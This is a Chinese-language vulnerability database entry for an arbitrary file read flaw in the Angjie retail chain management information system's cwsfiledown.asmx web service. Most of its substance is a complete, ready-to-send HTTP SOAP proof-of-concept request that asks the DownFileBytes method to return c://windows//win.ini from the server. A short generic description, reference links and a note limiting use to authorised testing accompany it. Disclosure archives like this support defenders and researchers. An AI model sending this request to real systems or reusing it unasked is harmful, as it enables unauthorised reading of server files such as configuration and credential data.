---
title: 昂捷商业连锁管理信息系统 cwsfiledown.asmx 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 昂捷商业连锁管理信息系统
published: '2024-11-26'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0b018273-dae8-41cc-b6f7-2e496086f3b6
biupoc_url: https://poc.biu.life/ti/K4zZVHyUMsU1hu3U1sIcW05nMLEGSYBI329_39WtvpGrZmWiZ7rYp36oRkBLuX-zLnEgBEQjGlaHnmKLnt_8JQ5n_2XQ4bsmXC5-YzULNeVIzle8Hf9rozGGqMHWZCCy6T4Ydu_3zZja
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%82%E6%8D%B7ERP/%E6%98%82%E6%8D%B7CRM%E7%B3%BB%E7%BB%9Fcwsfiledown.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1861362985740320770
---

# 昂捷商业连锁管理信息系统 cwsfiledown.asmx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K4zZVHyUMsU1hu3U1sIcW05nMLEGSYBI329_39WtvpGrZmWiZ7rYp36oRkBLuX-zLnEgBEQjGlaHnmKLnt_8JQ5n_2XQ4bsmXC5-YzULNeVIzle8Hf9rozGGqMHWZCCy6T4Ydu_3zZja) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：昂捷商业连锁管理信息系统
- **收录日期**：2024-11-26
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /EnjoyRMIS_WS/WS/FileDown/cwsfiledown.asmx HTTP/1.1
Host: {{Hostname}}
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 623
Content-Type: text/xml; charset=utf-8
Soapaction: "http://tempuri.org/DownFileBytes"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <DownFileBytes xmlns="http://tempuri.org/">
      <sFileName>c://windows//win.ini</sFileName>
      <iPosition>1</iPosition>
      <iReadBytesLen>100</iReadBytesLen>
      <bReadBytes>ICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg</bReadBytes>
    </DownFileBytes>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_昂捷商业连锁管理信息系统-cwsfiledown-asmx-任意文件读取漏洞.http`](../../pocs/2024/2024_昂捷商业连锁管理信息系统-cwsfiledown-asmx-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0b018273-dae8-41cc-b6f7-2e496086f3b6
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%82%E6%8D%B7ERP/%E6%98%82%E6%8D%B7CRM%E7%B3%BB%E7%BB%9Fcwsfiledown.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1861362985740320770
